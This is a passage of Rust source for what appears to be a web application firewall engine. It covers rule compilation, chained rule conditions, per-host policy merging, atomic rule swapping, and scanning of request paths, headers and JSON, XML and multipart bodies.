// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Beyhan Oğur
use crate::config::{ChainCondition, RuleConfig, RuleKind as ConfigRuleKind, RuleTarget};
use crate::fingerprint::FingerprintEngine;
use crate::normalize::{self, Transform};
use crate::response::CompiledLeakRules;
use crate::state::{
    BodyInspectionMode, BodyInspectionSettings, DEFAULT_BODY_INSPECTION_LIMIT_BYTES,
    DEFAULT_MAX_REQUEST_BODY_BYTES, DEFAULT_PARANOIA_LEVEL, HoneypotSettings, HostWafPolicy,
    MAX_PARANOIA_LEVEL, RequestHeadersSettings, ResponseInspectionSettings, RuleMode,
    SecurityHeadersSettings, WafMode, WafSettings,
};
use aho_corasick::{AhoCorasick, AhoCorasickBuilder};
use arc_swap::ArcSwap;
use pingora::http::RequestHeader;
use regex::RegexSetBuilder;
use std::fmt;
use std::sync::Arc;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RuleKind {
    Literal,
    Regex,
}

#[derive(Debug, Clone)]
pub struct RuleSpec {
    pub id: Arc<str>,
    pub category: Arc<str>,
    pub kind: RuleKind,
    pub target: RuleTarget,
    pub pattern: String,
    pub score: u32,
    pub paranoia_level: u8,
    pub transforms: Vec<Transform>,
    pub crs_id: Option<u32>,
    pub chain: Vec<ChainCondition>,
}

impl RuleSpec {
    pub fn literal(id: &str, category: &str, pattern: &str, score: u32) -> Self {
        Self {
            id: Arc::from(id),
            category: Arc::from(category),
            kind: RuleKind::Literal,
            target: RuleTarget::Any,
            pattern: pattern.to_owned(),
            score,
            paranoia_level: DEFAULT_PARANOIA_LEVEL,
            transforms: Vec::new(),
            crs_id: None,
            chain: Vec::new(),
        }
    }

    pub fn regex(id: &str, category: &str, pattern: &str, score: u32) -> Self {
        Self {
            id: Arc::from(id),
            category: Arc::from(category),
            kind: RuleKind::Regex,
            target: RuleTarget::Any,
            pattern: pattern.to_owned(),
            score,
            paranoia_level: DEFAULT_PARANOIA_LEVEL,
            transforms: Vec::new(),
            crs_id: None,
            chain: Vec::new(),
        }
    }

    pub fn with_target(mut self, target: RuleTarget) -> Self {
        self.target = target;
        self
    }

    pub fn with_paranoia_level(mut self, paranoia_level: u8) -> Self {
        self.paranoia_level = paranoia_level.clamp(1, MAX_PARANOIA_LEVEL);
        self
    }

    pub fn with_transforms(mut self, transforms: Vec<Transform>) -> Self {
        self.transforms = transforms;
        self
    }

    pub fn with_crs_id(mut self, crs_id: u32) -> Self {
        self.crs_id = Some(crs_id);
        self
    }

    pub fn try_from_config(cfg: &RuleConfig) -> Result<Self, WafError> {
        let kind = match cfg.kind {
            ConfigRuleKind::Literal => RuleKind::Literal,
            ConfigRuleKind::Regex => RuleKind::Regex,
        };
        let mut transforms = Vec::new();
        for raw in &cfg.transforms {
            match Transform::parse_strict(raw) {
                Ok(Some(transform)) => transforms.push(transform),
                Ok(None) => {}
                Err(reason) => {
                    return Err(WafError::Invalid(format!("rule '{}' {reason}", cfg.id)));
                }
            }
        }
        Ok(Self {
            id: Arc::from(cfg.id.as_str()),
            category: Arc::from(cfg.category.as_str()),
            kind,
            target: cfg.target,
            pattern: cfg.pattern.clone(),
            score: cfg.score,
            paranoia_level: cfg.paranoia_level.unwrap_or(DEFAULT_PARANOIA_LEVEL),
            transforms,
            crs_id: cfg.crs_id,
            chain: cfg.chain.clone(),
        })
    }
}

impl TryFrom<&RuleConfig> for RuleSpec {
    type Error = WafError;

    fn try_from(cfg: &RuleConfig) -> Result<Self, Self::Error> {
        Self::try_from_config(cfg)
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum FieldContext {
    Path,
    Query,
    UserAgent,
    Referer,
    Cookie,
    OtherHeader,
    Body,
}

fn matches_target(target: RuleTarget, ctx: FieldContext) -> bool {
    match target {
        RuleTarget::Any => true,
        RuleTarget::Path => ctx == FieldContext::Path,
        RuleTarget::Query => ctx == FieldContext::Query,
        RuleTarget::Headers => matches!(
            ctx,
            FieldContext::UserAgent
                | FieldContext::Referer
                | FieldContext::Cookie
                | FieldContext::OtherHeader
        ),
        RuleTarget::UserAgent => ctx == FieldContext::UserAgent,
        RuleTarget::Referer => ctx == FieldContext::Referer,
        RuleTarget::Cookie => ctx == FieldContext::Cookie,
        RuleTarget::Body => ctx == FieldContext::Body,
    }
}

/// Returns `(should_inspect, is_form_urlencoded)` for a request `Content-Type`.
/// Inspects JSON, XML, form-urlencoded, GraphQL, JS, text/*, and missing headers;
/// skips binary/multipart payloads.
pub fn is_inspectable_content_type(content_type: Option<&str>) -> (bool, bool) {
    let Some(raw) = content_type else {
        return (true, false);
    };
    let media_type = raw
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    if media_type.is_empty() {
        return (true, false);
    }
    if media_type == "application/x-www-form-urlencoded" {
        return (true, true);
    }
    if matches!(
        media_type.as_str(),
        "application/json" | "application/xml" | "application/graphql" | "application/javascript"
    ) || media_type.starts_with("text/")
        || media_type.ends_with("+json")
        || media_type.ends_with("+xml")
    {
        return (true, false);
    }
    (false, false)
}

#[derive(Debug, Clone)]
pub struct MatchedRule {
    pub id: Arc<str>,
    pub category: Arc<str>,
    pub score: u32,
}

#[derive(Debug, Clone, Default)]
pub struct Verdict {
    pub score: u32,
    pub matched: Vec<MatchedRule>,
    pub mode: WafMode,
    pub would_block: bool,
    pub blocked: bool,
}

#[derive(Debug)]
pub enum WafError {
    Regex(regex::Error),
    AhoCorasick(aho_corasick::BuildError),
    Invalid(String),
}

impl fmt::Display for WafError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            WafError::Regex(err) => write!(f, "invalid regex rule: {err}"),
            WafError::AhoCorasick(err) => write!(f, "invalid literal rule set: {err}"),
            WafError::Invalid(msg) => write!(f, "invalid waf build input: {msg}"),
        }
    }
}

impl std::error::Error for WafError {
    fn source(&self) -> Option<&(dyn std::error::Error + 'static)> {
        match self {
            WafError::Regex(err) => Some(err),
            WafError::AhoCorasick(err) => Some(err),
            WafError::Invalid(_) => None,
        }
    }
}

struct RuleGroup {
    transforms: Vec<Transform>,
    prefilter: AhoCorasick,
    prefilter_rules: Vec<RuleSpec>,
    deep: regex::RegexSet,
    deep_rules: Vec<RuleSpec>,
}

impl RuleGroup {
    fn build(transforms: Vec<Transform>, rules: Vec<RuleSpec>) -> Result<Self, WafError> {
        let mut literal_patterns: Vec<&str> = Vec::new();
        let mut regex_patterns: Vec<&str> = Vec::new();
        for rule in &rules {
            match rule.kind {
                RuleKind::Literal => literal_patterns.push(rule.pattern.as_str()),
                RuleKind::Regex => regex_patterns.push(rule.pattern.as_str()),
            }
        }
        let prefilter = AhoCorasickBuilder::new()
            .ascii_case_insensitive(true)
            .build(&literal_patterns)
            .map_err(WafError::AhoCorasick)?;
        let deep = RegexSetBuilder::new(regex_patterns.iter().copied())
            .case_insensitive(true)
            .build()
            .map_err(WafError::Regex)?;
        let mut prefilter_rules: Vec<RuleSpec> = Vec::new();
        let mut deep_rules: Vec<RuleSpec> = Vec::new();
        for rule in rules {
            match rule.kind {
                RuleKind::Literal => prefilter_rules.push(rule),
                RuleKind::Regex => deep_rules.push(rule),
            }
        }
        Ok(Self {
            transforms,
            prefilter,
            prefilter_rules,
            deep,
            deep_rules,
        })
    }
}

struct CompiledChainCond {
    target: RuleTarget,
    transforms: Vec<Transform>,
    matcher: ChainMatcher,
    negate: bool,
}

enum ChainMatcher {
    Literal(String),
    Regex(regex::Regex),
}

impl CompiledChainCond {
    fn compile(
        rule_id: &str,
        kind: RuleKind,
        target: RuleTarget,
        pattern: &str,
        transforms: Vec<Transform>,
        negate: bool,
    ) -> Result<Self, WafError> {
        let matcher = match kind {
            RuleKind::Literal => ChainMatcher::Literal(pattern.to_ascii_lowercase()),
            RuleKind::Regex => {
                let re = regex::RegexBuilder::new(pattern)
                    .case_insensitive(true)
                    .size_limit(10 * 1024 * 1024)
                    .build()
                    .map_err(|err| {
                        WafError::Invalid(format!("rule '{rule_id}' invalid chain regex: {err}"))
                    })?;
                ChainMatcher::Regex(re)
            }
        };
        Ok(Self {
            target,
            transforms,
            matcher,
            negate,
        })
    }

    fn matches_fields(&self, fields: &[(FieldContext, String)]) -> bool {
        let mut hit = false;
        for (ctx, value) in fields {
            if !matches_target(self.target, *ctx) || value.is_empty() {
                continue;
            }
            let is_path = matches!(ctx, FieldContext::Path);
            for variant in normalize::baseline_scan_variants(value, is_path) {
                let transformed = normalize::apply_transforms(variant.as_ref(), &self.transforms);
                let matched = match &self.matcher {
                    ChainMatcher::Literal(needle) => {
                        transformed.to_ascii_lowercase().contains(needle.as_str())
                    }
                    ChainMatcher::Regex(re) => re.is_match(transformed.as_ref()),
                };
                if matched {
                    hit = true;
                    break;
                }
            }
            if hit {
                break;
            }
        }
        if self.negate { !hit } else { hit }
    }
}

struct CompiledChainRule {
    id: Arc<str>,
    category: Arc<str>,
    score: u32,
    conditions: Vec<CompiledChainCond>,
}

struct RuleSet {
    threshold: u32,
    paranoia_level: u8,
    mode: WafMode,
    max_request_body_bytes: Option<u64>,
    body_inspection_limit_bytes: Option<u64>,
    body_inspection: Arc<BodyInspectionSettings>,
    security_headers: Arc<SecurityHeadersSettings>,
    request_headers: Arc<RequestHeadersSettings>,
    honeypot: Arc<HoneypotSettings>,
    response_inspection: Arc<ResponseInspectionSettings>,
    connection_pool: Arc<crate::state::ConnectionPoolSettings>,
    compression: Arc<crate::state::CompressionSettings>,
    leak_rules: Arc<CompiledLeakRules>,
    fingerprint: Arc<FingerprintEngine>,
    groups: Vec<RuleGroup>,
    chain_rules: Vec<CompiledChainRule>,
}

impl RuleSet {
    #[allow(clippy::too_many_arguments)]
    fn build(
        threshold: u32,
        paranoia_level: u8,
        rules: &[RuleSpec],
        mode: WafMode,
        max_request_body_bytes: Option<u64>,
        body_inspection_limit_bytes: Option<u64>,
        body_inspection: Arc<BodyInspectionSettings>,
        security_headers: Arc<SecurityHeadersSettings>,
        request_headers: Arc<RequestHeadersSettings>,
        honeypot: Arc<HoneypotSettings>,
        response_inspection: Arc<ResponseInspectionSettings>,
        connection_pool: Arc<crate::state::ConnectionPoolSettings>,
        compression: Arc<crate::state::CompressionSettings>,
        fingerprint: Arc<FingerprintEngine>,
    ) -> Result<Self, WafError> {
        if threshold == 0 {
            return Err(WafError::Invalid(
                "threshold must be greater than 0".to_string(),
            ));
        }

        let leak_rules = Arc::new(
            CompiledLeakRules::from_settings(&response_inspection)
                .map_err(|err| WafError::Invalid(format!("invalid response leak regex: {err}")))?,
        );

        let mut grouped: Vec<(Vec<Transform>, Vec<RuleSpec>)> = vec![(Vec::new(), Vec::new())];
        let mut chain_rules: Vec<CompiledChainRule> = Vec::new();
        for rule in rules {
            if rule.id.trim().is_empty() {
                return Err(WafError::Invalid("rule id must not be empty".to_string()));
            }
            if rule.pattern.trim().is_empty() {
                return Err(WafError::Invalid(format!(
                    "rule '{}' pattern must not be empty",
                    rule.id
                )));
            }
            if rule.paranoia_level > paranoia_level {
                continue;
            }
            if !rule.chain.is_empty() {
                let mut conditions = Vec::with_capacity(1 + rule.chain.len());
                conditions.push(CompiledChainCond::compile(
                    &rule.id,
                    rule.kind,
                    rule.target,
                    &rule.pattern,
                    rule.transforms.clone(),
                    false,
                )?);
                for cond in &rule.chain {
                    let kind = match cond.kind {
                        ConfigRuleKind::Literal => RuleKind::Literal,
                        ConfigRuleKind::Regex => RuleKind::Regex,
                    };
                    let mut transforms = Vec::new();
                    for raw in &cond.transforms {
                        match Transform::parse_strict(raw) {
                            Ok(Some(t)) => transforms.push(t),
                            Ok(None) => {}
                            Err(reason) => {
                                return Err(WafError::Invalid(format!(
                                    "rule '{}' {reason}",
                                    rule.id
                                )));
                            }
                        }
                    }
                    conditions.push(CompiledChainCond::compile(
                        &rule.id,
                        kind,
                        cond.target,
                        &cond.pattern,
                        transforms,
                        cond.negate,
                    )?);
                }
                chain_rules.push(CompiledChainRule {
                    id: Arc::clone(&rule.id),
                    category: Arc::clone(&rule.category),
                    score: rule.score,
                    conditions,
                });
                continue;
            }
            if let Some((_, bucket)) = grouped
                .iter_mut()
                .find(|(transforms, _)| *transforms == rule.transforms)
            {
                bucket.push(rule.clone());
            } else {
                grouped.push((rule.transforms.clone(), vec![rule.clone()]));
            }
        }
        let mut groups = Vec::with_capacity(grouped.len());
        for (transforms, group_rules) in grouped {
            groups.push(RuleGroup::build(transforms, group_rules)?);
        }

        Ok(Self {
            threshold,
            paranoia_level,
            mode,
            max_request_body_bytes,
            body_inspection_limit_bytes,
            body_inspection,
            security_headers,
            request_headers,
            honeypot,
            response_inspection,
            connection_pool,
            compression,
            leak_rules,
            fingerprint,
            groups,
            chain_rules,
        })
    }

    fn eval_chains(&self, fields: &[(FieldContext, String)], verdict: &mut Verdict) {
        for chain in &self.chain_rules {
            if verdict.matched.iter().any(|m| m.id == chain.id) {
                continue;
            }
            if chain.conditions.iter().all(|c| c.matches_fields(fields)) {
                verdict.score = verdict.score.saturating_add(chain.score);
                verdict.matched.push(MatchedRule {
                    id: Arc::clone(&chain.id),
                    category: Arc::clone(&chain.category),
                    score: chain.score,
                });
            }
        }
    }

    fn record(verdict: &mut Verdict, rule: &RuleSpec) {
        if verdict.matched.iter().any(|matched| matched.id == rule.id) {
            return;
        }
        verdict.score = verdict.score.saturating_add(rule.score);
        verdict.matched.push(MatchedRule {
            id: Arc::clone(&rule.id),
            category: Arc::clone(&rule.category),
            score: rule.score,
        });
    }

    fn scan_field(&self, field: &str, ctx: FieldContext, verdict: &mut Verdict) {
        if field.is_empty() {
            return;
        }
        let is_path = matches!(ctx, FieldContext::Path);
        for variant in normalize::baseline_scan_variants(field, is_path) {
            for group in &self.groups {
                if group.prefilter_rules.is_empty() && group.deep_rules.is_empty() {
                    continue;
                }
                let transformed = normalize::apply_transforms(variant.as_ref(), &group.transforms);
                let scan_field = transformed.as_ref();
                for found in group.prefilter.find_overlapping_iter(scan_field) {
                    if let Some(rule) = group.prefilter_rules.get(found.pattern().as_usize())
                        && matches_target(rule.target, ctx)
                    {
                        Self::record(verdict, rule);
                    }
                }
                for index in group.deep.matches(scan_field).iter() {
                    if let Some(rule) = group.deep_rules.get(index)
                        && matches_target(rule.target, ctx)
                    {
                        Self::record(verdict, rule);
                    }
                }
            }
        }
    }
}

/// Merges a per-domain [`HostWafPolicy`] override onto the global [`WafSettings`].
pub fn effective_host_settings(global: &WafSettings, policy: &HostWafPolicy) -> WafSettings {
    let rule_mode = policy.rule_mode.unwrap_or(global.rule_mode);
    let rules = match rule_mode {
        RuleMode::CustomOnly => {
            if policy.custom_rules.is_empty() {
                global.rules.clone()
            } else {
                policy.custom_rules.clone()
            }
        }
        RuleMode::Auto => {
            let mut merged: Vec<RuleConfig> = global
                .rules
                .iter()
                .filter(|rule| !policy.custom_rules.iter().any(|h| h.id == rule.id))
                .cloned()
                .collect();
            merged.extend(policy.custom_rules.iter().cloned());
            merged
        }
    };
    WafSettings {
        rate_limit: global.rate_limit.clone(),
        blacklist_ips: global.blacklist_ips.clone(),
        allowlist_ips: global.allowlist_ips.clone(),
        trusted_proxies: global.trusted_proxies.clone(),
        ip_feeds: global.ip_feeds.clone(),
        threshold: policy.threshold.unwrap_or(global.threshold),
        paranoia_level: policy.paranoia_level.unwrap_or(global.paranoia_level),
        rules,
        mode: policy.mode.unwrap_or(global.mode),
        max_request_body_bytes: global.max_request_body_bytes,
        body_inspection_limit_bytes: policy
            .body_inspection_limit_bytes
            .or(global.body_inspection_limit_bytes),
        security_headers: global.security_headers.clone(),
        geoip: global.geoip.clone(),
        challenge: global.challenge.clone(),
        rule_mode,
        disabled_builtin_categories: policy
            .disabled_builtin_categories
            .clone()
            .unwrap_or_else(|| global.disabled_builtin_categories.clone()),
        body_inspection: policy
            .body_inspection
            .clone()
            .unwrap_or_else(|| global.body_inspection.clone()),
        request_headers: global.request_headers.clone(),
        honeypot: global.honeypot.clone(),
        response_inspection: global.response_inspection.clone(),
        alerting: global.alerting.clone(),
        syslog: global.syslog.clone(),
        icap: global.icap.clone(),
        connection_pool: global.connection_pool.clone(),
        compression: global.compression.clone(),
        fingerprint: global.fingerprint.clone(),
        cache: global.cache.clone(),
        bots: global.bots.clone(),
    }
}

fn build_rule_set(settings: &WafSettings) -> Result<RuleSet, WafError> {
    let configured_rules: Vec<RuleSpec> = settings
        .rules
        .iter()
        .map(RuleSpec::try_from_config)
        .collect::<Result<_, _>>()?;
    let rules = match settings.rule_mode {
        RuleMode::CustomOnly => configured_rules,
        RuleMode::Auto => {
            let disabled: Vec<String> = settings
                .disabled_builtin_categories
                .iter()
                .map(|c| c.trim().to_ascii_lowercase())
                .collect();
            let mut combined: Vec<RuleSpec> = builtin_rules()
                .into_iter()
                .filter(|rule| {
                    let cat_disabled = disabled.iter().any(|c| c == rule.category.as_ref());
                    let overridden = settings.rules.iter().any(|r| r.id == rule.id.as_ref());
                    !cat_disabled && !overridden
                })
                .collect();
            combined.extend(configured_rules);
            combined
        }
    };
    RuleSet::build(
        settings.threshold,
        settings.paranoia_level,
        &rules,
        settings.mode,
        settings.max_request_body_bytes,
        settings.body_inspection_limit_bytes,
        Arc::new(settings.body_inspection.clone()),
        Arc::new(settings.security_headers.clone()),
        Arc::new(settings.request_headers.clone()),
        Arc::new(settings.honeypot.clone()),
        Arc::new(settings.response_inspection.clone()),
        Arc::new(settings.connection_pool.clone()),
        Arc::new(settings.compression.clone()),
        Arc::new(FingerprintEngine::from_settings(&settings.fingerprint)),
    )
}

pub struct CompiledRuleSet(RuleSet);

pub struct WafEngine {
    rules: ArcSwap<RuleSet>,
}

impl fmt::Debug for WafEngine {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let set = self.rules.load();
        f.debug_struct("WafEngine")
            .field("threshold", &set.threshold)
            .field("paranoia_level", &set.paranoia_level)
            .field("mode", &set.mode)
            .field(
                "prefilter_rules",
                &set.groups
                    .iter()
                    .map(|g| g.prefilter_rules.len())
                    .sum::<usize>(),
            )
            .field(
                "deep_rules",
                &set.groups.iter().map(|g| g.deep_rules.len()).sum::<usize>(),
            )
            .finish()
    }
}

impl WafEngine {
    pub fn new(threshold: u32, rules: Vec<RuleSpec>) -> Result<Self, WafError> {
        let set = RuleSet::build(
            threshold,
            MAX_PARANOIA_LEVEL,
            &rules,
            WafMode::Block,
            Some(DEFAULT_MAX_REQUEST_BODY_BYTES),
            Some(DEFAULT_BODY_INSPECTION_LIMIT_BYTES),
            Arc::new(BodyInspectionSettings::default()),
            Arc::new(SecurityHeadersSettings::default()),
            Arc::new(RequestHeadersSettings::default()),
            Arc::new(HoneypotSettings::default()),
            Arc::new(ResponseInspectionSettings::default()),
            Arc::new(crate::state::ConnectionPoolSettings::default()),
            Arc::new(crate::state::CompressionSettings::default()),
            Arc::new(FingerprintEngine::default()),
        )?;
        Ok(Self {
            rules: ArcSwap::from_pointee(set),
        })
    }

    pub fn builtin(threshold: u32) -> Result<Self, WafError> {
        Self::new(threshold, builtin_rules())
    }

    pub fn from_settings(settings: &WafSettings) -> Result<Self, WafError> {
        let set = build_rule_set(settings)?;
        Ok(Self {
            rules: ArcSwap::from_pointee(set),
        })
    }

    pub fn mode(&self) -> WafMode {
        self.rules.load().mode
    }

    pub fn max_request_body_bytes(&self) -> Option<u64> {
        self.rules.load().max_request_body_bytes
    }

    pub fn body_inspection_limit_bytes(&self) -> Option<u64> {
        self.rules.load().body_inspection_limit_bytes
    }

    pub fn security_headers(&self) -> Arc<SecurityHeadersSettings> {
        Arc::clone(&self.rules.load().security_headers)
    }

    pub fn request_headers(&self) -> Arc<RequestHeadersSettings> {
        Arc::clone(&self.rules.load().request_headers)
    }

    pub fn honeypot(&self) -> Arc<HoneypotSettings> {
        Arc::clone(&self.rules.load().honeypot)
    }

    pub fn response_inspection(&self) -> Arc<ResponseInspectionSettings> {
        Arc::clone(&self.rules.load().response_inspection)
    }

    pub fn connection_pool(&self) -> Arc<crate::state::ConnectionPoolSettings> {
        Arc::clone(&self.rules.load().connection_pool)
    }

    pub fn compression(&self) -> Arc<crate::state::CompressionSettings> {
        Arc::clone(&self.rules.load().compression)
    }

    pub fn compiled_leak_rules(&self) -> Arc<CompiledLeakRules> {
        Arc::clone(&self.rules.load().leak_rules)
    }

    pub fn fingerprint_engine(&self) -> Arc<FingerprintEngine> {
        Arc::clone(&self.rules.load().fingerprint)
    }

    /// Evaluates whether a request body should be inspected under the active
    /// `BodyInspectionSettings`. Returns `(should_inspect, is_form_urlencoded)`.
    pub fn should_inspect_body(&self, path: &str, content_type: Option<&str>) -> (bool, bool) {
        let set = self.rules.load();
        if set.body_inspection_limit_bytes.is_none() {
            return (false, false);
        }
        let cfg = &set.body_inspection;
        if cfg.mode == BodyInspectionMode::Off {
            return (false, false);
        }
        if cfg
            .excluded_paths
            .iter()
            .any(|prefix| !prefix.trim().is_empty() && path.starts_with(prefix.trim()))
        {
            return (false, false);
        }
        match cfg.mode {
            BodyInspectionMode::Off => (false, false),
            BodyInspectionMode::Auto => {
                if cfg.inspect_multipart
                    && content_type
                        .and_then(|raw| raw.split(';').next())
                        .is_some_and(|m| m.trim().eq_ignore_ascii_case("multipart/form-data"))
                {
                    (true, false)
                } else {
                    is_inspectable_content_type(content_type)
                }
            }
            BodyInspectionMode::Custom => {
                let media_type = content_type
                    .and_then(|raw| raw.split(';').next())
                    .map(|s| s.trim().to_ascii_lowercase())
                    .unwrap_or_default();
                let matched = cfg.content_types.iter().any(|pattern| {
                    let p = pattern.trim().to_ascii_lowercase();
                    if p.ends_with('/') {
                        media_type.starts_with(&p)
                    } else {
                        media_type == p
                    }
                });
                if matched {
                    (true, media_type == "application/x-www-form-urlencoded")
                } else {
                    (false, false)
                }
            }
        }
    }

    /// Lock-free rule swap: builds the new set first, then atomically stores it.
    /// Preserves the currently active WAF mode, body limits, body inspection, and security headers.
    pub fn reload(&self, threshold: u32, rules: Vec<RuleSpec>) -> Result<(), WafError> {
        let current = self.rules.load();
        let set = RuleSet::build(
            threshold,
            current.paranoia_level,
            &rules,
            current.mode,
            current.max_request_body_bytes,
            current.body_inspection_limit_bytes,
            Arc::clone(&current.body_inspection),
            Arc::clone(&current.security_headers),
            Arc::clone(&current.request_headers),
            Arc::clone(&current.honeypot),
            Arc::clone(&current.response_inspection),
            Arc::clone(&current.connection_pool),
            Arc::clone(&current.compression),
            Arc::clone(&current.fingerprint),
        )?;
        self.rules.store(Arc::new(set));
        Ok(())
    }

    /// Compiles a rule set from persisted settings without mutating the live engine.
    pub fn compile_ruleset(settings: &WafSettings) -> Result<CompiledRuleSet, WafError> {
        build_rule_set(settings).map(CompiledRuleSet)
    }

    /// Atomically installs a previously compiled rule set.
    pub fn swap_ruleset(&self, compiled: CompiledRuleSet) {
        self.rules.store(Arc::new(compiled.0));
    }

    /// Applies persisted WAF settings live. The new rule set is built first;
    /// on error the previously active rules remain in place.
    pub fn apply_settings(&self, settings: &WafSettings) -> Result<(), WafError> {
        let compiled = Self::compile_ruleset(settings)?;
        self.swap_ruleset(compiled);
        Ok(())
    }

    /// Inspect URI path, query, and all header names and values (normalized first).
    pub fn inspect(&self, req: &RequestHeader) -> Verdict {
        let set = self.rules.load();
        let mut verdict = Verdict::default();
        let collect_chains = !set.chain_rules.is_empty();
        let mut chain_fields: Vec<(FieldContext, String)> = Vec::new();

        let path = normalize::decode_percent(req.uri.path());
        set.scan_field(&path, FieldContext::Path, &mut verdict);
        if collect_chains {
            chain_fields.push((FieldContext::Path, path.into_owned()));
        }

        if let Some(query) = req.uri.query() {
            let decoded_query = normalize::decode_query(query);
            set.scan_field(&decoded_query, FieldContext::Query, &mut verdict);
            if collect_chains {
                chain_fields.push((FieldContext::Query, decoded_query.into_owned()));
            }
        }

        for (name, value) in req.headers.iter() {
            let header_name = name.as_str();
            let ctx = if header_name.eq_ignore_ascii_case("user-agent") {
                FieldContext::UserAgent
            } else if header_name.eq_ignore_ascii_case("referer") {
                FieldContext::Referer
            } else if header_name.eq_ignore_ascii_case("cookie") {
                FieldContext::Cookie
            } else {
                FieldContext::OtherHeader
            };
            let decoded_name = normalize::decode_percent(header_name);
            set.scan_field(&decoded_name, FieldContext::OtherHeader, &mut verdict);
            if collect_chains {
                chain_fields.push((FieldContext::OtherHeader, decoded_name.into_owned()));
            }
            let raw = String::from_utf8_lossy(value.as_bytes());
            let decoded = normalize::decode_percent(raw.as_ref());
            set.scan_field(&decoded, ctx, &mut verdict);
            if collect_chains {
                chain_fields.push((ctx, decoded.into_owned()));
            }
        }

        if collect_chains {
            set.eval_chains(&chain_fields, &mut verdict);
        }

        verdict.mode = set.mode;
        verdict.would_block = verdict.score >= set.threshold;
        verdict.blocked = verdict.would_block && set.mode == WafMode::Block;
        verdict
    }

    /// Inspect a bounded request body buffer using structural parsers for JSON,
    /// XML, and `multipart/form-data` (skipping binary file payloads), combined
    /// with the prior header/path/query verdict.
    pub fn inspect_body_structured(
        &self,
        body: &[u8],
        content_type: Option<&str>,
        existing_score: u32,
        existing_matched: &[MatchedRule],
    ) -> Verdict {
        let set = self.rules.load();
        let mut verdict = Verdict {
            score: existing_score,
            matched: existing_matched.to_vec(),
            mode: set.mode,
            would_block: false,
            blocked: false,
        };
        let collect_chains = !set.chain_rules.is_empty();
        let mut chain_fields: Vec<(FieldContext, String)> = Vec::new();
        let mut scan = |field: &str| {
            if field.is_empty() {
                return;
            }
            set.scan_field(field, FieldContext::Body, &mut verdict);
            if collect_chains && chain_fields.len() < 256 {
                chain_fields.push((FieldContext::Body, field.to_owned()));
            }
        };

        let media_type = content_type
            .and_then(|raw| raw.split(';').next())
            .map(|s| s.trim().to_ascii_lowercase())
            .unwrap_or_default();

        if media_type == "application/x-www-form-urlencoded" {
            let raw = String::from_utf8_lossy(body);
            let decoded = normalize::decode_query(raw.as_ref());
            scan(decoded.as_ref());
        } else if media_type == "application/json" || media_type.ends_with("+json") {
            let mut extracted = Vec::new();
            if let Ok(value) = serde_json::from_slice::<serde_json::Value>(body) {
                extract_json_strings(&value, 0, &mut extracted);
                for item in &extracted {
                    scan(item);
                }
            } else {
                let raw = String::from_utf8_lossy(body);
                let decoded = normalize::decode_percent(raw.as_ref());
                scan(decoded.as_ref());
            }
        } else if media_type == "application/xml"
            || media_type == "text/xml"
            || media_type.ends_with("+xml")
        {
            let raw = String::from_utf8_lossy(body);
            let extracted = extract_xml_segments(raw.as_ref());
            for item in &extracted {
                scan(item);
            }
            scan(raw.as_ref());
        } else if media_type == "multipart/form-data" {
            if let Some(boundary) = extract_multipart_boundary(content_type.unwrap_or("")) {
                inspect_multipart_parts(body, &boundary, &mut scan);
            }
        } else {
            let raw = String::from_utf8_lossy(body);
            let decoded = normalize::decode_percent(raw.as_ref());
            scan(decoded.as_ref());
        }

        if collect_chains && !chain_fields.is_empty() {
            set.eval_chains(&chain_fields, &mut verdict);
        }

        verdict.would_block = verdict.score >= set.threshold;
        verdict.blocked = verdict.would_block && set.mode == WafMode::Block;
        verdict
    }

    /// Inspect a bounded request body buffer and combine/dedupe matches with
    /// the prior header/path/query verdict.
    pub fn inspect_body(
        &self,
        body: &[u8],
        form_urlencoded: bool,
        existing_score: u32,
        existing_matched: &[MatchedRule],
    ) -> Verdict {
        let ct = if form_urlencoded {
            Some("application/x-www-form-urlencoded")
        } else {
            None
        };
        self.inspect_body_structured(body, ct, existing_score, existing_matched)
    }
}

fn extract_json_strings(value: &serde_json::Value, depth: usize, out: &mut Vec<String>) {
    if depth > 16 || out.len() >= 256 {
        return;
    }
    match value {
        serde_json::Value::String(s) => out.push(s.clone()),
        serde_json::Value::Array(items) => {
            for item in items {
                extract_json_strings(item, depth + 1, out);
                if out.len() >= 256 {
                    break;
                }
            }
        }
        serde_json::Value::Object(map) => {
            for (k, v) in map {
                if out.len() >= 256 {
                    break;
                }
                out.push(k.clone());
                extract_json_strings(v, depth + 1, out);
            }
        }
        _ => {}
    }
}

fn extract_xml_segments(input: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut rest = input;
    while out.len() < 256 {
        let Some(lt) = rest.find('<') else {
            let text = rest.trim();
            if !text.is_empty() {
                out.push(text.to_string());
            }
            break;
        };
        let text = rest[..lt].trim();
        if !text.is_empty() {
            out.push(text.to_string());
        }
        let after_lt = &rest[lt..];
        let Some(gt) = after_lt.find('>') else {
            out.push(after_lt.to_string());
            break;
        };
        let tag = &after_lt[..=gt];
        let upper = tag.to_ascii_uppercase();
        if upper.starts_with("<!DOCTYPE") || upper.starts_with("<!ENTITY") {
            out.push(tag.to_string());
        } else {
            // Extract quoted attribute values.
            let mut attr_rest = tag;
            while let Some(pos) = attr_rest.find(['"', '\'']) {
                let quote = attr_rest[pos..].chars().next().unwrap_or('"');
                let inner = &attr_rest[pos + quote.len_utf8()..];
                if let Some(end) = inner.find(quote) {
                    let val = &inner[..end];
                    if !val.is_empty() && out.len() < 256 {
                        out.push(val.to_string());
                    }
                    attr_rest = &inner[end + quote.len_utf8()..];
                } else {
                    break;
                }
            }
        }
        rest = &after_lt[gt + 1..];
    }
    out
}

fn extract_multipart_boundary(content_type: &str) -> Option<String> {
    for part in content_type.split(';').skip(1) {
        let trimmed = part.trim();
        if let Some((k, v)) = trimmed.split_once('=')
            && k.trim().eq_ignore_ascii_case("boundary")
        {
            let val = v.trim().trim_matches('"').trim_matches('\'');
            if !val.is_empty() && val.len() <= 200 {
                return Some(val.to_string());
            }
        }
    }
    None
}

fn is_binary_part_content_type(content_type: Option<&str>) -> bool {
    let Some(raw) = content_type else {
        return false;
    };
    let media = raw
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    media.starts_with("image/")
        || media.starts_with("video/")
        || media.starts_with("audio/")
        || matches!(
